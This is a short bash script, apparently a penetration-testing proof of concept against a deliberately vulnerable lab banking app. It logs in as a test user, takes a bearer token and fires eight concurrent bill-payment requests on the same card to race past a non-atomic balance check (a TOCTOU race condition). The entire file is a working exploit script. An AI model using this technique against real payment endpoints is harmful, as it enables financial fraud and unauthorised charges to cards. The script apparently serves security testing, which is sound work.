#!/usr/bin/env bash
# Race condition (TOCTOU) on bill payment creation. The endpoint checks card
# balance/frozen-status THEN deducts in a separate step with no transaction
# atomicity (confirmed in source: "Vulnerability: No transaction atomicity").
# Fires several concurrent payment requests against the same card to test whether
# the balance check can be raced past.
TARGET=${1:-192.0.2.141}
TOKEN=$(curl -s -X POST http://$TARGET:8083/login -H "Content-Type: application/json" \
  -d '{"username":"alice","password":"alice123"}' | python3 -c "import sys,json; print(json.load(sys.stdin).get('token',''))")

echo "[RaceCondition-BillPayment] Firing 8 concurrent payments against card_id=1..."
for i in $(seq 1 8); do
  curl -s --max-time 10 -X POST "http://$TARGET:8083/api/bill-payments/create" \
    -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
    -d '{"biller_id":1,"amount":100,"payment_method":"virtual_card","card_id":1}' \
    -o /dev/null -w "req$i -> %{http_code}\n" &
done
wait
